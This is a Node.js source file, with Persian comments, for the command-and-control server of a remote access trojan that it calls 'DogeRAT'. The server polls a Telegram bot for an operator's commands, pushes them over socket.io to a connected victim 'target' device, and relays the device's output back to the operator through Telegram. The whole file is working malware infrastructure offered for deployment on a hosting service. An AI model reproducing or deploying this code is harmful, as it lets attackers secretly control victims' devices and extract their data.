const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const axios = require('axios');
const cors = require('cors');

const app = express();
const server = http.createServer(app);
const io = socketIo(server, {
  cors: {
    origin: "*",
    methods: ["GET", "POST"]
  }
});

// تنظیمات از متغیر محیطی (Render)
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

if (!BOT_TOKEN || !CHAT_ID) {
  console.error("❌ Missing BOT_TOKEN or CHAT_ID in environment variables!");
  process.exit(1);
}

const TELEGRAM_API = `https://api.telegram.org/bot${BOT_TOKEN}`;

// ذخیره socket متصل
let targetSocket = null;

app.use(cors());
app.use(express.json());

// روت سلام (برای تست Render)
app.get('/', (req, res) => {
  res.json({ status: "DogeRAT Server Running", target: targetSocket ? "Connected" : "Disconnected" });
});

// دریافت دستورات از تلگرام (webhook یا polling — اینجا polling)
setInterval(async () => {
  try {
    const offset = global.lastUpdateId || 0;
    const url = `${TELEGRAM_API}/getUpdates?offset=${offset}&timeout=30`;
    const res = await axios.get(url);
    
    if (res.data.ok) {
      for (const update of res.data.result) {
        global.lastUpdateId = update.update_id + 1;
        
        if (update.message && update.message.text) {
          const text = update.message.text;
          const chatId = update.message.chat.id.toString();

          if (chatId === CHAT_ID) {
            console.log(`📩 Command: ${text}`);
            
            // ارسال دستور به دستگاه (اگر متصل باشه)
            if (targetSocket) {
              targetSocket.emit('command', { cmd: text });
              // تأیید دریافت
              axios.post(`${TELEGRAM_API}/sendMessage`, {
                chat_id: CHAT_ID,
                text: `📤 Sent to device: ${text}`
              }).catch(console.error);
            } else {
              axios.post(`${TELEGRAM_API}/sendMessage`, {
                chat_id: CHAT_ID,
                text: "⚠️ Device not connected!"
              }).catch(console.error);
            }
          }
        }
      }
    }
  } catch (e) {
    console.error("Poll error:", e.message);
  }
}, 5000);

// Socket.io: اتصال دستگاه
io.on('connection', (socket) => {
  console.log('📱 Device connected');
  targetSocket = socket;

  // اطلاع به اپراتور
  axios.post(`${TELEGRAM_API}/sendMessage`, {
    chat_id: CHAT_ID,
    text: "✅ Device connected!"
  }).catch(console.error);

  // دریافت خروجی از دستگاه
  socket.on('response', (data) => {
    axios.post(`${TELEGRAM_API}/sendMessage`, {
      chat_id: CHAT_ID,
      text: `📥 Response:\n${data.text || data}`
    }).catch(console.error);
  });

  socket.on('disconnect', () => {
    console.log('📵 Device disconnected');
    targetSocket = null;
  });
});

// Render port
const PORT = process.env.PORT || 10000;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Server running on port ${PORT}`);
});